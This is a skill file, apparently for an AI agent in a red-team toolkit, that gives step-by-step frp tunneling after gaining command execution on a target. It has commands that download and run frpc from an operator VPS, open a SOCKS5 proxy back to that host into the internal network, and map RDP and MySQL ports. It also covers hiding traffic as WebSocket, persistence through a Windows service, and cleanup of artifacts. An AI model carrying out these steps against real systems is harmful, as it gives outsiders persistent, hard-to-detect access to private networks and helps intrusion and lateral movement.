---
name: frp-tunnel
description: "frp intranet tunneling: run frps on your own VPS and frpc on the target to establish stable SOCKS5 and port forwarding"
whenToUse: When you already have command execution/RCE, the target has outbound connectivity, and you need a long-lived stable tunnel or direct port mapping to internal services
role: internal
enabled: true
---

# frp (Intranet Tunneling — Most Stable Long-Lived Tunnel)

> **Load VPS config first**: all `$REDTEAM_VPS_HOST` / `$VPS_USER` values in this skill come from local configuration,
> initially written to `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh`. Source it before running commands:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If not configured yet, run `setup.sh` once (see skill `redteam-setup`), which also validates SSH connectivity and the payload server.

`frp` is the **most stable and widely used** tunneling method: run `frps` (server) on the VPS and `frpc` (client) on the target to expose an internal SOCKS5 proxy or arbitrary internal ports externally. Compared to suo5/chisel, it is **built for long-term stability** (auto-reconnect, multiplexing, TLS) and suits persistent internal network channels after initial access.

**Division of labor**: WebShell available -> `suo5-tunnel`; command execution only and need rapid internal entry -> `chisel-tunnel`; **long-term stability + handing mapped ports directly to the operator** -> this skill.

## Local Binaries

| File | Path | Purpose |
| --- | --- | --- |
| frps | `$DSH_HOME/redteam/toolkit/frp/frps` | Server on VPS |
| frpc | `$DSH_HOME/redteam/toolkit/frp/frpc` | Client on target |

Synced to the VPS payload directory at `http://$REDTEAM_VPS_HOST:9100/`. Example `frps` configs are also on the VPS.

## 1. VPS Side: Start frps (Do This First)

```bash
# 1) Upload and prepare (local -> VPS)
scp -i $DSH_HOME/redteam/toolkit/vps/id_rsa \
    $DSH_HOME/redteam/toolkit/frp/frps $VPS_USER@$REDTEAM_VPS_HOST:/root/frps

# 2) Write config (on VPS)
cat > /root/frps.toml <<'EOF'
bindPort = 7000                 # frpc connection port
auth.method = "token"
auth.token = "<random_strong_token>"   # Mandatory: always set a token on a public VPS, otherwise scanners will abuse it

# Optional: vhostHTTPPort / vhostHTTPSPort for HTTP-type tunneling
EOF

# 3) Run inside tmux (survives SSH disconnect)
tmux new -s frps
/root/frps -c /root/frps.toml
```

**VPS security group rules**: allow `7000` (frpc control port) + any forwarded ports (e.g., `1080`, `13389`).

## 2. Target Side: Run frpc

```bash
# 1) Download binary (via existing command execution)
curl -s http://$REDTEAM_VPS_HOST:9100/frpc -o /tmp/frpc && chmod +x /tmp/frpc

# 2) Write config
cat > /tmp/frpc.toml <<'EOF'
serverAddr = "$REDTEAM_VPS_HOST"
serverPort = 7000
auth.method = "token"
auth.token = "<same_token_as_frps>"

# 1) Internal SOCKS5 (most useful: reaches the entire internal network)
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"

# 2) Specific port mapping (e.g., internal RDP -> VPS 13389)
# [[proxies]]
# name = "rdp"
# type = "tcp"
# localIP = "10.0.0.5"
# localPort = 3389
# remotePort = 13389

# 3) Optional: HTTP type (combine with frps vhostHTTPPort when only 80/443 egress is allowed)
# [[proxies]]
# name = "web"
# type = "tcp"
# localIP = "10.0.0.6"
# localPort = 8080
# remotePort = 18080
EOF

# 3) Run detached in background (nohup + auto-reconnect on drop)
nohup /tmp/frpc -c /tmp/frpc.toml > /tmp/frpc.log 2>&1 &
# Windows target: frpc.exe -c C:\Windows\Temp\frpc.toml (can register a service via sc create for persistence)
```

## 3. Using the Tunnel Locally

```bash
# SOCKS5 mode: VPS:1080 is the internal network entry point
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
# Config contains: socks5 $REDTEAM_VPS_HOST 1080
# Do NOT edit /etc/proxychains4.conf; point -f to a temporary config under runs/

# Port-mapping mode: connect directly to the VPS port
rdesktop $REDTEAM_VPS_HOST:13389
mysql -h $REDTEAM_VPS_HOST -P 13306 -u root -p
```

## 4. Variants for Restricted Egress

| Restriction | Mitigation |
| --- | --- |
| Only 80/443 outbound allowed | Set frps `bindPort = 443` (or try HTTP mode on 80 first) and match the port in frpc |
| TLS middlebox inspection | frp's built-in `transport.tls.enable = true` (enabled by default); switch to `transport.protocol = "kcp"` or `websocket` if needed |
| Target has no outbound access | frp cannot be used -> switch to WebShell tunneling (`suo5-tunnel`) |
| Must blend with normal traffic | `transport.protocol = "websocket"` + `transport.tls.enable = true` (egress on 443 looks like ordinary WebSocket traffic) |

## 5. Persistence and Discipline

1. **Always run under tmux (server) / nohup (client)**, otherwise the tunnel dies the moment your session disconnects.
2. **Always configure `auth.token` on the server**: port 7000 on a public VPS is continuously scanned across the internet; running without a token exposes the internal network to anyone.
3. **Never reuse tokens**: generate a fresh random token per exercise and tear down immediately afterward with `pkill frps` / `pkill frpc`.
4. **Minimize target artifacts**: place binaries and configs in `/tmp` and clean up afterward; on Windows use the `Temp` directory.
5. Operate directly on user-provided targets; if the user appends additional scope (e.g., a specific C-block or domain), follow the updated scope.

## 6. Output and Ingestion (Mandatory)

1. **Register the tunnel via `redteam_tunnel_add`** with all fields filled:
   - `kind`: `frp`;
   - `listen`: actual operator address (e.g., `$REDTEAM_VPS_HOST:1080`);
   - `entry`: target-side entry point (e.g., `/tmp/frpc on 10.0.0.6 -> VPS:7000`);
   - `reach`: **verified reachable subnets**;
   - `entry_kind`: **`target-outbound`** (target connects outbound to our frps — standard for frp);
     If you only opened a proxy on your own VPS, mark it `self-only` -> flagged as not counting as a boundary breach;
   - `command`: full frps and frpc commands + key config details (with token sanitized).
2. **Live verification**: run `curl --socks5-hostname $REDTEAM_VPS_HOST:1080 http://<internal_target>/` and register as active only after it succeeds; then re-verify with `redteam_session_check`.
3. **Scoring**: `boundary` (tunnel reaches internal network; record `"tunnel_addr|reachable_subnet|verified_internal_target"` in `evidence`); lateral movement through it scores `server-host`.
4. **Handoff to user**: provide a copy-pasteable `socks5://$REDTEAM_VPS_HOST:1080` URI or mapped port with exact host and port.
5. Record every key step with `redteam_chain_add` (`stage_code=boundary-logical`), putting the exact command in `tool` and a response summary in `result` (e.g., `frpc registered successfully, proxy socks5 start success`).
